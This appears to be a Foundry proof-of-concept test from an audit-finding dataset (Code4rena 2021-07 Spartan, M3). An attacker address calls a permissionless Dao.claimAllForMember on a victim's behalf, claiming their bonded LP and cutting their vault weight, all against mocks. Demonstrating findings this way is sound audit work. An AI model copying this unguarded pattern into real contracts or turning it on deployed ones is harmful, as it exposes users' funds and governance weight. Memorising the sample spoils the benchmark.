// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-07-spartan__M3
// Bug: Dao.claimAllForMember(member) is permissionless, allowing anyone to claim unlocked bonded LP tokens for any member and reduce their BondVault weight.
// Test: Deploys Dao with a mock BondVault, lists a bond asset, and has an unauthorized attacker call claimAllForMember(victim), asserting the victim's LP is claimed and weight reduced.
pragma solidity 0.8.3;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2021-07-spartan/M3_Dao.sol";

contract MockBase {
    function secondsPerEra() external pure returns (uint256) {
        return 86400;
    }
}

contract MockBondVault {
    mapping(address => uint256) public memberWeight;
    mapping(address => bool) public claimedFor;
    uint256 public unlockedAmount = 100e18;

    function setMemberWeight(address member, uint256 weight) external {
        memberWeight[member] = weight;
    }

    function calcBondedLP(address, address) external view returns (uint256) {
        return unlockedAmount;
    }

    function claimForMember(address, address member) external {
        claimedFor[member] = true;
        memberWeight[member] -= unlockedAmount;
        unlockedAmount = 0;
    }
}

contract Dao_poc is Test {
    Dao dao;
    MockBase mockBase;
    MockBondVault mockBondVault;

    address asset = address(0xAAA1);
    address victim = address(0x1111);
    address attacker = address(0xBAD);

    function setUp() public {
        mockBase = new MockBase();
        mockBondVault = new MockBondVault();
        mockBondVault.setMemberWeight(victim, 1000e18);

        dao = new Dao(address(mockBase));
        dao.setVaultAddresses(address(0), address(mockBondVault), address(0));
        dao.listBondAsset(asset);
    }

    function test_claimAllForMember_permissionless() public {
        assertEq(mockBondVault.memberWeight(victim), 1000e18);
        assertFalse(mockBondVault.claimedFor(victim));

        vm.prank(attacker);
        bool ok = dao.claimAllForMember(victim);
        assertTrue(ok);

        assertTrue(mockBondVault.claimedFor(victim));
        assertEq(mockBondVault.memberWeight(victim), 900e18);
    }
}
